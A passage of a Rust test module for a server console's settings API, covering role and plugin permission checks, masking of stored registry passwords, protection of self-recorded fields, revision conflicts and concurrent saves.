            console_version: Some("v0.1.0".into()),
            ..Default::default()
        };

        preserve_self_recorded_fields(&mut incoming, &current);
        assert_eq!(
            incoming.console_version.as_deref(),
            Some("v0.1.0"),
            "an omitted console_version must be restored from the DB, not wiped"
        );
    }

    #[test]
    fn update_rejects_attempt_to_overwrite_console_version() {
        // An operator (or crafted client) tries to spoof the recorded version.
        let mut incoming = AppSettings {
            console_version: Some("v9.9.9-spoofed".into()),
            ..Default::default()
        };
        let current = AppSettings {
            console_version: Some("v0.1.0".into()),
            ..Default::default()
        };

        preserve_self_recorded_fields(&mut incoming, &current);
        assert_eq!(
            incoming.console_version.as_deref(),
            Some("v0.1.0"),
            "the API must not be able to overwrite the self-recorded console_version"
        );
    }

    /// A saved settings page must neither wipe the profile the console
    /// recorded nor set it: the standalone proxy decides from it whether it
    /// may start containers on the control plane (ADR-134).
    #[test]
    fn a_settings_save_can_neither_wipe_nor_change_the_recorded_serve_profile() {
        let current = AppSettings {
            serve_profile: Some("control-plane".into()),
            ..Default::default()
        };
        for sent in [None, Some("full".to_string())] {
            let mut incoming = AppSettings {
                serve_profile: sent,
                ..Default::default()
            };
            preserve_self_recorded_fields(&mut incoming, &current);
            assert_eq!(incoming.serve_profile.as_deref(), Some("control-plane"));
        }
        let json =
            serde_json::to_string(&AppSettingsResponse::from(current)).expect("serialize response");
        assert!(!json.contains("serve_profile"));
    }

    // ADR-024: cluster_dns must be visible in the GET /settings response so
    // operators can read and toggle the feature flag. No masking — it's a
    // plain bool with no sensitive content.
    #[test]
    fn response_surfaces_cluster_dns_disabled_by_default() {
        let settings = AppSettings::default();
        let response = AppSettingsResponse::from(settings);
        assert!(
            !response.cluster_dns.enabled,
            "cluster_dns.enabled must be false in the default response"
        );
    }

    #[test]
    fn response_surfaces_cluster_dns_when_enabled() {
        let mut settings = AppSettings::default();
        settings.cluster_dns.enabled = true;
        let response = AppSettingsResponse::from(settings);
        assert!(
            response.cluster_dns.enabled,
            "cluster_dns.enabled=true must survive the AppSettings->AppSettingsResponse conversion"
        );
        // Confirm it serializes into the JSON response body
        let json = serde_json::to_string(&response).expect("serialize response");
        assert!(
            json.contains("\"cluster_dns\""),
            "cluster_dns must appear in the settings response JSON"
        );
        assert!(json.contains("\"enabled\":true"));
    }

    // The precondition that makes the preserve step necessary: the GET response
    // never carries console_version, so the field cannot round-trip from a
    // client and would default to None on any PUT.
    #[test]
    fn response_never_exposes_console_version() {
        let settings = AppSettings {
            console_version: Some("v0.1.0".into()),
            ..Default::default()
        };
        let json = serde_json::to_string(&AppSettingsResponse::from(settings))
            .expect("serialize response");
        assert!(
            !json.contains("console_version"),
            "console_version must not appear in the settings response"
        );
        assert!(!json.contains("v0.1.0"));
    }

    #[test]
    fn only_off_to_on_delivery_defaults_are_checked_for_availability() {
        let off = AppSettings::default();
        let cloudflare_on = AppSettings {
            cloudflare_new_projects: true,
            ..Default::default()
        };
        let bunny_on = AppSettings {
            bunny_new_projects: true,
            ..Default::default()
        };
        assert_eq!(
            newly_enabled_delivery_defaults(&off, &cloudflare_on),
            vec!["cloudflare"]
        );
        assert_eq!(
            newly_enabled_delivery_defaults(&off, &bunny_on),
            vec!["bunny"]
        );
        assert_eq!(
            newly_enabled_delivery_defaults(&cloudflare_on, &bunny_on),
            vec!["bunny"]
        );
        // An unrelated save that keeps a stored default unchanged is not
        // re-validated, nor is switching a default off.
        assert!(newly_enabled_delivery_defaults(&cloudflare_on, &cloudflare_on).is_empty());
        assert!(newly_enabled_delivery_defaults(&bunny_on, &off).is_empty());
    }

    #[test]
    fn one_future_project_delivery_provider_is_allowed() {
        let mut settings = AppSettings::default();
        assert!(!conflicting_delivery_defaults(&settings));
        settings.cloudflare_new_projects = true;
        assert!(!conflicting_delivery_defaults(&settings));
        settings.bunny_new_projects = true;
        assert!(conflicting_delivery_defaults(&settings));
        settings.cloudflare_new_projects = false;
        assert!(!conflicting_delivery_defaults(&settings));
    }

    // ── authentication through the router ───────────────────────────────

    pub(super) struct NoopAuditLogger;

    #[temps_core::async_trait::async_trait]
    impl AuditLogger for NoopAuditLogger {
        async fn create_audit_log(
            &self,
            _operation: &dyn AuditOperation,
        ) -> temps_core::AuditResult<()> {
            Ok(())
        }
    }

    struct AllowSensitiveActions;

    #[temps_core::async_trait::async_trait]
    impl temps_core::SensitiveActionAuthorizer for AllowSensitiveActions {
        async fn authorize(
            &self,
            _action: &temps_core::SensitiveAction,
            _principal: &temps_core::SensitiveActionPrincipal,
        ) -> Result<
            temps_core::SensitiveActionDecision,
            temps_core::SensitiveActionAuthorizationError,
        > {
            Ok(temps_core::SensitiveActionDecision::Allow)
        }
    }

    /// The settings router with no auth middleware in front of it: no request
    /// carries an `AuthContext`, and the database has no queued results, so a
    /// handler that got past `RequireAuth` would fail with a 500, not a 401.
    fn unauthenticated_settings_router() -> Router {
        let db = Arc::new(
            sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Postgres).into_connection(),
        );
        configure_routes().with_state(settings_test_state(db, Arc::new(NoopAuditLogger)))
    }

    /// The audit writer over `db`. Where a request came from is looked up in
    /// a database of its own, so it takes no result queued for the test.
    fn security_audit_over(db: Arc<sea_orm::DatabaseConnection>) -> Arc<temps_audit::AuditService> {
        let geoip = Arc::new(temps_geo::geoip_service::GeoIpService::Mock(
            temps_geo::geoip_service::MockGeoIpService::new(),
        ));
        let lookups = Arc::new(
            sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Postgres).into_connection(),
        );
        Arc::new(temps_audit::AuditService::new(
            db,
            Arc::new(temps_geo::IpAddressService::new(lookups, geoip)),
        ))
    }

    pub(crate) fn settings_test_state(
        db: Arc<sea_orm::DatabaseConnection>,
        audit: Arc<dyn AuditLogger>,
    ) -> Arc<SettingsState> {
        Arc::new(SettingsState {
            config_service: Arc::new(ConfigService::new(
                Arc::new(
                    temps_config::ServerConfig::new(
                        "127.0.0.1:3000".to_string(),
                        "postgresql://test".to_string(),
                        None,
                        None,
                    )
                    .expect("ServerConfig::new"),
                ),
                db.clone(),
            )),
            encryption_service: Arc::new(
                temps_core::EncryptionService::new(&"11".repeat(32))
                    .expect("valid test encryption key"),
            ),
            audit_service: audit,
            security_audit_service: security_audit_over(db.clone()),
            sensitive_action_authorizer: Arc::new(AllowSensitiveActions),
            route_table_refresher: None,
            enrollment_token_service: Arc::new(
                temps_config::enrollment_tokens::EnrollmentTokenService::new(db),
            ),
            update_status: None,
            self_updater: None,
            clickhouse_health: None,
        })
    }

    #[derive(Default)]
    pub(crate) struct IdentityAudit(pub(crate) std::sync::Mutex<Vec<(String, String)>>);

    #[temps_core::async_trait::async_trait]
    impl AuditLogger for IdentityAudit {
        async fn create_audit_log(
            &self,
            operation: &dyn AuditOperation,
        ) -> temps_core::AuditResult<()> {
            self.0
                .lock()
                .unwrap()
                .push((operation.operation_type(), operation.serialize()?));
            Ok(())
        }
    }

    #[tokio::test]
    async fn platform_identity_settings_require_write_permission() {
        use tower::ServiceExt;
        let request = axum::http::Request::builder()
            .method("PUT")
            .uri("/settings")
            .header(header::CONTENT_TYPE, "application/json")
            .extension(guard_principal(temps_auth::Role::Reader))
            .extension(RequestMetadata {
                ip_address: "127.0.0.1".to_string(),
                user_agent: "test".to_string(),
                headers: Default::default(),
                visitor_id_cookie: None,
                session_id_cookie: None,
                base_url: "http://localhost".to_string(),
                scheme: "http".to_string(),
                host: "localhost".to_string(),
                is_secure: false,
            })
            .body(axum::body::Body::from(
                r#"{"expose_platform_identity":true}"#,
            ))
            .unwrap();
        let response = unauthenticated_settings_router()
            .oneshot(request)
            .await
            .unwrap();
        assert_eq!(response.status(), StatusCode::FORBIDDEN);
    }

    /// A plugin granted every read permission still learns nothing about the
    /// tokens a machine joins with, while an administrator does.
    #[tokio::test]
    async fn join_and_enrollment_tokens_are_never_read_by_a_plugin() {
        use tower::ServiceExt;
        for uri in ["/settings/join-token/status", "/settings/enrollment-tokens"] {
            let admin = guard_principal(temps_auth::Role::Admin);
            let everything = || temps_auth::permissions::Permission::all();
            let (plugin, delegation) = admin.delegated_to_plugin(
                everything(),
                everything()
                    .into_iter()
                    .map(|permission| (permission, temps_auth::GrantedProjects::All)),
            );
            for (auth, refused) in [(admin, false), (plugin, true)] {
                let request = axum::http::Request::builder()
                    .uri(uri)
                    .extension(auth)
                    .body(axum::body::Body::empty())
                    .unwrap();
                let response = unauthenticated_settings_router()
                    .oneshot(request)
                    .await
                    .unwrap();
                assert_eq!(response.status() == StatusCode::FORBIDDEN, refused, "{uri}");
            }
            assert!(
                matches!(
                    delegation.last_denial(),
                    Some(temps_auth::DelegationDenial::NeverDelegable(_))
                ),
                "{uri}"
            );
        }
    }

    /// #2081: admin A reads the settings, admin B saves a change, then A
    /// saves what it read with another field changed. A's save is refused
    /// with a 409 naming both revisions instead of reverting B's change.
    #[test]
    fn the_settings_revision_follows_every_setting_a_save_writes_but_no_credential() {
        let base = AppSettings::default();
        let revision = settings_revision(&base);
        let mut templated = base.clone();
        templated.environment_hostname_template = Some("{env}-{project}".to_string());
        assert_ne!(settings_revision(&templated), revision);
        let mut production = base.clone();
        production.production_hostname_template = Some("{project}".to_string());
        assert_ne!(settings_revision(&production), revision);
        let mut reserved = base.clone();
        reserved.control_plane_resources.enforce_reservations =
            !reserved.control_plane_resources.enforce_reservations;
        assert_ne!(settings_revision(&reserved), revision);

        // A stored credential never reaches the revision (it is masked).
        let mut with_password = base.clone();
        with_password.docker_registry.password = Some("first".to_string());
        let mut rotated = base.clone();
        rotated.docker_registry.password = Some("second".to_string());
        assert_eq!(
            settings_revision(&with_password),
            settings_revision(&rotated)
        );
    }

    /// Every top-level setting is either in the revision or one a
    /// `PUT /settings` never writes, so a new setting cannot be left out of
    /// it unnoticed (and a save of it reverted without a conflict).
    #[test]
    fn every_setting_is_in_the_revision_or_kept_from_the_stored_row() {
        // Written by their own endpoints or by the system; the generic save
        // keeps the stored values (`update_settings_checked`,
        // `preserve_self_recorded_fields`).
        const NOT_WRITTEN_BY_A_SETTINGS_SAVE: [&str; 9] = [
            "anonymous_telemetry_enabled",
            "blob",
            "console_version",
            "kv",
            "managed_service_healthchecks",
            "serve_profile",
            // Written only by PATCH /settings/private-server.
            "private_server",
            "shield",
            // Written only by PATCH /vault-agent/proxy.
            "vault_agent_proxy",
        ];
        let schema = <AppSettings as utoipa::PartialSchema>::schema();
        let response = <AppSettingsResponse as utoipa::PartialSchema>::schema();
        let properties = |schema: utoipa::openapi::RefOr<utoipa::openapi::schema::Schema>| {
            match serde_json::to_value(schema).unwrap_or_default()["properties"].as_object() {
                Some(properties) => properties.keys().cloned().collect::<Vec<_>>(),
                None => Vec::new(),
            }
        };
        let in_view = properties(response);
        let settings = properties(schema);
        assert!(
            in_view.len() > 10 && settings.len() > 10,
            "the schemas list their properties"
        );
        let missing: Vec<String> = settings
            .into_iter()
            .filter(|key| {
                !in_view.contains(key)
                    && !REVISION_WRITABLE_OUTSIDE_THE_VIEW.contains(&key.as_str())
                    && !NOT_WRITTEN_BY_A_SETTINGS_SAVE.contains(&key.as_str())
            })
            .collect();
        assert!(
            missing.is_empty(),
            "settings outside the revision: {missing:?}; add each to \
             REVISION_WRITABLE_OUTSIDE_THE_VIEW, or, if a settings save keeps its stored \
             value, to NOT_WRITTEN_BY_A_SETTINGS_SAVE"
        );
    }

    /// The stored registry password leaves for no other registry, whether the
    /// client echoes its mask or leaves it out.
    #[tokio::test]
    async fn a_save_that_names_another_registry_gives_the_password_again() {
        use tower::ServiceExt;
        if !temps_test_utils::docker_available().await {
            eprintln!("Skipping registry password save test: Docker unavailable");
            return;
        }
        let test_db = temps_test_utils::TestDatabase::with_migrations()
            .await
            .expect("test database");
        let state = settings_test_state(test_db.connection_arc(), Arc::new(NoopAuditLogger));
        let mut stored = AppSettings::default();
        stored.docker_registry.enabled = true;
        stored.docker_registry.registry_url = Some("https://registry.example.com".into());
        stored.docker_registry.username = Some("robot".into());
        stored.docker_registry.password = Some("stored-pass".into());
        state.config_service.update_settings(stored).await.unwrap();

        let save = |registry: serde_json::Value| {
            let state = state.clone();
            async move {
                let request = axum::http::Request::builder()
                    .method("PUT")
                    .uri("/settings")
                    .header(header::CONTENT_TYPE, "application/json")
                    .extension(guard_principal(temps_auth::Role::Admin))
                    .extension(RequestMetadata {
                        ip_address: "127.0.0.1".to_string(),
                        user_agent: "test".to_string(),
                        headers: Default::default(),
                        visitor_id_cookie: None,
                        session_id_cookie: None,
                        base_url: "http://localhost".to_string(),
                        scheme: "http".to_string(),
                        host: "localhost".to_string(),
                        is_secure: false,
                    })
                    .body(axum::body::Body::from(
                        serde_json::json!({ "docker_registry": registry }).to_string(),
                    ))
                    .unwrap();
                let response = configure_routes()
                    .with_state(state.clone())
                    .oneshot(request)
                    .await
                    .unwrap();
                let stored = state.config_service.get_settings_uncached().await.unwrap();
                let registry = stored.docker_registry;
                (
                    response.status(),
                    registry.registry_url.unwrap_or_default(),
                    registry.password.unwrap_or_default(),
                )
            }
        };
        let kept = |status| {
            (
                status,
                "https://registry.example.com".to_string(),
                "stored-pass".to_string(),
            )
        };
        for body in [
            serde_json::json!({ "registry_url": "https://other.example.com", "password": "******" }),
            serde_json::json!({ "registry_url": "https://other.example.com" }),
            serde_json::json!({ "registry_url": "http://registry.example.com" }),
            serde_json::json!({ "registry_url": null, "password": "******" }),
        ] {
            assert_eq!(
                save(body.clone()).await,
                kept(StatusCode::BAD_REQUEST),
                "{body}"
            );
        }

        let same = serde_json::json!({
            "registry_url": "https://registry.example.com", "username": "other", "password": "******"
        });
        assert_eq!(save(same).await, kept(StatusCode::OK));

        let moved = serde_json::json!({
            "registry_url": "https://other.example.com", "password": "other-pass"
        });
        assert_eq!(
            save(moved).await,
            (
                StatusCode::OK,
                "https://other.example.com".to_string(),
                "other-pass".to_string()
            )
        );
        let cleared = serde_json::json!({ "registry_url": null, "password": null });
        assert_eq!(
            save(cleared).await,
            (StatusCode::OK, String::new(), String::new())
        );
    }

    // Reported case: with a public ingress URL inside the preview domain
    // already stored, turning on "allow updates from the console" failed with
    // "Preview Domain Conflicts With Public Ingress URL" although neither
    // field was part of the save.
    #[tokio::test]
    async fn an_unrelated_save_keeps_a_stored_colliding_ingress_pair_and_reports_it() {
        use tower::ServiceExt;
        if !temps_test_utils::docker_available().await {
            eprintln!("Skipping stored ingress collision save test: Docker unavailable");
            return;
        }
        let test_db = temps_test_utils::TestDatabase::with_migrations()
            .await
            .expect("test database");
        let state = settings_test_state(test_db.connection_arc(), Arc::new(NoopAuditLogger));
        let call = |method: &str, uri: &str, body: Option<serde_json::Value>| {
            let state = state.clone();
            let request = axum::http::Request::builder()
                .method(method)
                .uri(uri)
                .header(header::CONTENT_TYPE, "application/json")
                .extension(guard_principal(temps_auth::Role::Admin))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".to_string(),
                    user_agent: "test".to_string(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".to_string(),
                    scheme: "http".to_string(),
                    host: "localhost".to_string(),
                    is_secure: false,
                })
                .body(match body {
                    Some(body) => axum::body::Body::from(body.to_string()),
                    None => axum::body::Body::empty(),
                })
                .unwrap();
            async move {
                let response = configure_routes()
                    .with_state(state)
                    .oneshot(request)
                    .await
                    .unwrap();
                let status = response.status();
                let body = axum::body::to_bytes(response.into_body(), 1 << 20)
                    .await
                    .unwrap();
                let body: serde_json::Value = serde_json::from_slice(&body).unwrap_or_default();
                (status, body)
            }
        };
        let store_pair = |ingress: &'static str, preview: &'static str| {
            let config_service = state.config_service.clone();
            async move {
                let mut stored = config_service.get_settings_uncached().await.unwrap();
                stored.public_ingress_url = Some(ingress.to_string());
                stored.preview_domain = preview.to_string();
                config_service.update_settings(stored).await.unwrap();
            }
        };

        // Stored directly, as an install that predates the rule has it.
        store_pair(
            "https://ingress.preview.example.test",
            "preview.example.test",
        )
        .await;

        let (status, body) = call(
            "PUT",
            "/settings",
            Some(serde_json::json!({ "self_update": { "enabled": true } })),
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        let (_, after) = call("GET", "/settings", None).await;
        assert_eq!(
            after["public_ingress_url"], "https://ingress.preview.example.test",
            "{after}"
        );
        assert_eq!(after["preview_domain"], "preview.example.test", "{after}");
        assert_eq!(after["self_update"]["enabled"], true, "{after}");

        let (status, ingress) = call("GET", "/settings/public-ingress", None).await;
        assert_eq!(status, StatusCode::OK, "{ingress}");
        let conflict = ingress["preview_domain_conflict"]
            .as_str()
            .unwrap_or_else(|| panic!("the stored collision is reported: {ingress}"));
        assert!(
            conflict.contains("ingress.preview.example.test"),
            "{conflict}"
        );
        assert_eq!(ingress["setup_path"], "/settings#public-ingress");

        // Changing the ingress URL into the preview domain is still refused.
        let (status, refused) = call(
            "PUT",
            "/settings",
            Some(serde_json::json!({
                "public_ingress_url": "https://callbacks.preview.example.test",
            })),
        )
        .await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{refused}");
        assert_eq!(refused["field"], "public_ingress_url", "{refused}");

        // Moving the preview domain onto a stored ingress host that did not
        // collide is still refused, and changes nothing.
        store_pair("https://hooks.example.test", "preview.example.test").await;
        let (status, refused) = call(
            "PUT",
            "/settings",
            Some(serde_json::json!({ "preview_domain": "example.test" })),
        )
        .await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{refused}");
        assert_eq!(
            refused["title"], "Preview Domain Conflicts With Public Ingress URL",
            "{refused}"
        );
        let (_, after) = call("GET", "/settings", None).await;
        assert_eq!(after["preview_domain"], "preview.example.test", "{after}");
        let (_, ingress) = call("GET", "/settings/public-ingress", None).await;
        assert!(ingress["preview_domain_conflict"].is_null(), "{ingress}");
    }

    // The exemption for a stored colliding pair holds for the snapshot the
    // save was validated on. A repair that lands between that snapshot and an
    // unconditional save's write must not be reverted by it.
    #[tokio::test]
    async fn a_late_unconditional_save_does_not_restore_a_repaired_colliding_pair() {
        if !temps_test_utils::docker_available().await {
            eprintln!("Skipping colliding pair race test: Docker unavailable");
            return;
        }
        let test_db = temps_test_utils::TestDatabase::with_migrations()
            .await
            .expect("test database");
        let state = settings_test_state(test_db.connection_arc(), Arc::new(NoopAuditLogger));
        let service = state.config_service.clone();

        let mut snapshot = service.get_settings_uncached().await.unwrap();
        snapshot.public_ingress_url = Some("https://ingress.preview.example.test".into());
        snapshot.preview_domain = "preview.example.test".into();
        service.update_settings(snapshot.clone()).await.unwrap();
        let snapshot = service.get_settings_uncached().await.unwrap();

        // The late save: an unrelated change merged onto the snapshot, which
        // keeps the colliding pair through the exemption.
        let mut late = snapshot.clone();
        late.external_url = Some("https://console.example.test".into());

        // A repair commits first.
        let mut repaired = snapshot.clone();
        repaired.public_ingress_url = Some("https://hooks.example.test".into());
        service.update_settings(repaired).await.unwrap();

        let refused = service
            .update_settings_checked(
                late.clone(),
                temps_config::GeoLicenseKeyIntent::Unchanged,
                TrustedPrivateNetworksIntent::Unchanged,
                TrustedProxyRangesIntent::Unchanged,
                Some(temps_config::SettingsRevisionCheck {
                    expected: None,
                    revision_of: settings_revision,
                    merge_base: Some(snapshot.clone()),
                }),
                None,
                &temps_core::Clearance::Settled,
            )
            .await;
        assert!(
            matches!(
                refused,
                Err(temps_config::ConfigServiceError::MergeBaseMoved)
            ),
            "the late save must be refused, not restore the pair"
        );
        let stored = service.get_settings_uncached().await.unwrap();
        assert_eq!(
            stored.public_ingress_url.as_deref(),
            Some("https://hooks.example.test"),
            "the repair is kept"
        );
        assert_eq!(
            stored.external_url, snapshot.external_url,
            "nothing of the late save landed"
        );
    }

    /// ADR-136: password reset links point at the external URL. The save is
    /// refused before anything is written, so the mock only holds the read.
    #[tokio::test]
    async fn moving_the_external_url_is_refused_while_approvals_are_on() {
        use tower::ServiceExt;

        struct Policy;

        #[temps_core::async_trait::async_trait]
        impl temps_core::SensitiveActionAuthorizer for Policy {
            async fn authorize(
                &self,
                action: &temps_core::SensitiveAction,
                _principal: &temps_core::SensitiveActionPrincipal,
            ) -> Result<
                temps_core::SensitiveActionDecision,
                temps_core::SensitiveActionAuthorizationError,
            > {
                Ok(
                    if matches!(action, temps_core::SensitiveAction::ChangeExternalUrl) {
                        temps_core::SensitiveActionDecision::RequireApproval
                    } else {
                        temps_core::SensitiveActionDecision::Allow
                    },
                )
            }
        }

        let console = Some("https://console.example.test");
        for (stored, url, refused) in [
            (console, "https://elsewhere.example.test", true),
            (console, "", true),
            (None, "https://console.example.test", true),
            (console, "https://console.example.test", false),
            // The console repeats the address it read, blank when none is set.
            (console, " https://console.example.test/ ", false),
            (None, "", false),
        ] {
            let stored = AppSettings {
                external_url: stored.map(str::to_string),
                ..Default::default()
            };
            let now = chrono::Utc::now();
            let db = Arc::new(
                sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Postgres)
                    .append_query_results([vec![temps_entities::settings::Model {
                        id: 1,
                        data: serde_json::to_value(&stored).unwrap(),
                        created_at: now,
                        updated_at: now,
                    }]])
                    .into_connection(),
            );
            let state = Arc::try_unwrap(settings_test_state(db, Arc::new(NoopAuditLogger)))
                .unwrap_or_else(|_| panic!("one handle"));
            let state = Arc::new(SettingsState {
                sensitive_action_authorizer: Arc::new(Policy),
                ..state
            });
            let request = axum::http::Request::builder()
                .method("PUT")
                .uri("/settings")
                .header(header::CONTENT_TYPE, "application/json")
                .extension(guard_principal(temps_auth::Role::Admin))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".to_string(),
                    user_agent: "test".to_string(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".to_string(),
                    scheme: "http".to_string(),
                    host: "localhost".to_string(),
                    is_secure: false,
                })
                .body(axum::body::Body::from(
                    serde_json::json!({ "external_url": url }).to_string(),
                ))
                .unwrap();
            let response = configure_routes()
                .with_state(state)
                .oneshot(request)
                .await
                .unwrap();
            let status = response.status();
            let body = axum::body::to_bytes(response.into_body(), 1 << 20)
                .await
                .unwrap();
            let body: serde_json::Value = serde_json::from_slice(&body).unwrap_or_default();
            assert_eq!(
                body["error_code"] == "APPROVAL_NOT_AVAILABLE",
                refused,
                "{url}: {body}"
            );
            if refused {
                assert_eq!(status, StatusCode::FORBIDDEN);
            }
        }
    }

    /// The session lifetime is saved within its range and refused outside
    /// it, with nothing written.
    #[tokio::test]
    async fn the_session_lifetime_is_saved_in_range_and_refused_outside_it() {
        use tower::ServiceExt;
        if !temps_test_utils::external_database_configured()
            && !temps_test_utils::docker_available().await
        {
            eprintln!("Skipping session lifetime settings test: Docker unavailable");
            return;
        }
        let test_db = temps_test_utils::TestDatabase::with_migrations()
            .await
            .expect("test database");
        let state = settings_test_state(test_db.connection_arc(), Arc::new(NoopAuditLogger));
        let call = |method: &str, body: Option<serde_json::Value>| {
            let state = state.clone();
            let request = axum::http::Request::builder()
                .method(method)
                .uri("/settings")
                .header(header::CONTENT_TYPE, "application/json")
                .extension(guard_principal(temps_auth::Role::Admin))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".to_string(),
                    user_agent: "test".to_string(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".to_string(),
                    scheme: "http".to_string(),
                    host: "localhost".to_string(),
                    is_secure: false,
                })
                .body(match body {
                    Some(body) => axum::body::Body::from(body.to_string()),
                    None => axum::body::Body::empty(),
                })
                .unwrap();
            async move {
                let response = configure_routes()
                    .with_state(state)
                    .oneshot(request)
                    .await
                    .unwrap();
                let status = response.status();
                let body = axum::body::to_bytes(response.into_body(), 1 << 20)
                    .await
                    .unwrap();
                let body: serde_json::Value = serde_json::from_slice(&body).unwrap_or_default();
                (status, body)
            }
        };

        let (status, initial) = call("GET", None).await;
        assert_eq!(status, StatusCode::OK, "{initial}");
        assert_eq!(initial["session_lifetime_hours"], 168, "{initial}");

        let (status, refused) = call(
            "PUT",
            Some(serde_json::json!({ "session_lifetime_hours": 0 })),
        )
        .await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{refused}");
        assert_eq!(refused["field"], "session_lifetime_hours", "{refused}");
        let (_, after_refusal) = call("GET", None).await;
        assert_eq!(after_refusal["session_lifetime_hours"], 168);

        let (status, saved) = call(
            "PUT",
            Some(serde_json::json!({ "session_lifetime_hours": 12 })),
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{saved}");
        let (_, after_save) = call("GET", None).await;
        assert_eq!(after_save["session_lifetime_hours"], 12);
    }

    /// Two operators each flip one hardening switch at the same moment, each
    /// sending only that field, as the Node Transport card does. Both saves
    /// read the settings before either writes; both are answered as saved, so
    /// both must be stored: turning mTLS on must not turn the shared join
    /// token back on.
    #[tokio::test]
    async fn two_partial_saves_at_once_both_stay() {
        use sea_orm::{ColumnTrait, ConnectionTrait, EntityTrait, QueryFilter, TransactionTrait};
        use tower::ServiceExt;
        if !temps_test_utils::docker_available().await {
            eprintln!("Skipping concurrent partial saves test: Docker unavailable");
            return;
        }
        let test_db = temps_test_utils::TestDatabase::with_migrations()
            .await
            .expect("test database");
        let db = test_db.connection_arc();
        // Both saves change a security setting, so each is stored with an
        // audit record, which names an account that exists.
        sea_orm::ActiveModelTrait::insert(
            sea_orm::IntoActiveModel::<temps_entities::users::ActiveModel>::into_active_model(
                rotation_test_user(false),
            ),
            db.as_ref(),
        )
        .await
        .expect("the administrator who saves");
        let audit = Arc::new(IdentityAudit::default());
        let state = settings_test_state(db.clone(), audit.clone());
        let mut stored = state.config_service.get_settings_uncached().await.unwrap();
        stored.multi_node.require_mtls = false;
        stored.multi_node.legacy_shared_token_enabled = true;
        state.config_service.update_settings(stored).await.unwrap();

        let save = |body: serde_json::Value| {
            let request = axum::http::Request::builder()
                .method("PUT")
                .uri("/settings")
                .header(header::CONTENT_TYPE, "application/json")
                .extension(guard_principal(temps_auth::Role::Admin))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".to_string(),
                    user_agent: "test".to_string(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".to_string(),
                    scheme: "http".to_string(),
                    host: "localhost".to_string(),
                    is_secure: false,
                })
                .body(axum::body::Body::from(body.to_string()))
                .unwrap();
            let router = configure_routes().with_state(state.clone());
            tokio::spawn(async move { router.oneshot(request).await.unwrap().status() })
        };

        // Holding the row makes both saves read and merge the same settings
        // and then wait to write.
        let holder = db.begin().await.unwrap();
        holder
            .execute_unprepared("SELECT id FROM settings WHERE id = 1 FOR UPDATE")
            .await
            .unwrap();
        let mtls = save(serde_json::json!({ "multi_node": { "require_mtls": true } }));
        let token =
            save(serde_json::json!({ "multi_node": { "legacy_shared_token_enabled": false } }));
        let waiting = async {
            loop {
                let row = db
                    .query_one(sea_orm::Statement::from_string(
                        sea_orm::DatabaseBackend::Postgres,
                        "SELECT COUNT(*) AS waiting FROM pg_stat_activity \
                         WHERE datname = current_database() AND wait_event_type = 'Lock' \
                           AND query ILIKE '%settings%FOR UPDATE%'",
                    ))
                    .await
                    .unwrap()
                    .unwrap();
                if row.try_get::<i64>("", "waiting").unwrap() >= 2 {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(20)).await;
            }
        };
        tokio::time::timeout(std::time::Duration::from_secs(30), waiting)
            .await
            .expect("both saves wait for the settings row");
        holder.rollback().await.unwrap();

        assert_eq!(mtls.await.unwrap(), StatusCode::OK);
        assert_eq!(token.await.unwrap(), StatusCode::OK);
        let stored = state.config_service.get_settings_uncached().await.unwrap();
        assert!(stored.multi_node.require_mtls, "one operator's change");
        assert!(
            !stored.multi_node.legacy_shared_token_enabled,
            "the other's: the shared join token stays off"
        );
        assert_eq!(
            audit
                .0
                .lock()
                .unwrap()
                .iter()
                .filter(|(operation, _)| operation == "SETTINGS_UPDATED")
                .count(),
            2,
            "one record per save, none for the merge that was redone"
        );
        // The record of each security change is stored with it: one per save,
        // naming only what that save changed.
        let mut recorded: Vec<serde_json::Value> = temps_entities::audit_logs::Entity::find()
            .filter(
                temps_entities::audit_logs::Column::OperationType.eq("SECURITY_SETTINGS_UPDATED"),
            )
            .all(db.as_ref())
            .await
            .unwrap()
            .into_iter()
            .map(|row| {
                serde_json::from_str::<serde_json::Value>(&row.data).unwrap()["changes"].take()
            })
            .collect();
        recorded.sort_by_key(|changes| changes.to_string());
        assert_eq!(
            recorded,
            [
                serde_json::json!({
                    "multi_node.legacy_shared_token_enabled": {"from": true, "to": false},
                }),
                serde_json::json!({"multi_node.require_mtls": {"from": false, "to": true}}),
            ]
        );
    }

    async fn store_administrator_with_mfa(db: &sea_orm::DatabaseConnection) {
        use sea_orm::{ActiveModelTrait, ColumnTrait, EntityTrait, QueryFilter, Set};
        use temps_entities::{roles, types::RoleType, user_roles, users};

        let user = users::ActiveModel {
            email: Set("second-factor-admin@example.test".to_string()),
            name: Set("Administrator".to_string()),
            email_verified: Set(true),
            mfa_enabled: Set(true),
            ..Default::default()
        }
        .insert(db)
        .await
        .unwrap();
        let name = RoleType::Admin.as_str();
        let stored = roles::Entity::find()
            .filter(roles::Column::Name.eq(name))
            .one(db)
            .await
            .unwrap();
        let role_id = match stored {
            Some(role) => role.id,
            None => {
                let role = roles::ActiveModel {
                    name: Set(name.to_string()),
                    ..Default::default()
                };
                role.insert(db).await.unwrap().id
            }
        };
        user_roles::ActiveModel {
            user_id: Set(user.id),
            role_id: Set(role_id),
            ..Default::default()
        }
        .insert(db)
        .await
        .unwrap();
    }

    /// Requiring a second factor from everybody needs an administrator who has
    /// one, so nobody signs the last working administrator out; turning it off
    /// and saving anything else needs none.
    #[tokio::test]
    async fn requiring_a_second_factor_from_everybody_needs_ones_own_first() {
        use sea_orm::{ColumnTrait, EntityTrait, QueryFilter, QueryOrder};
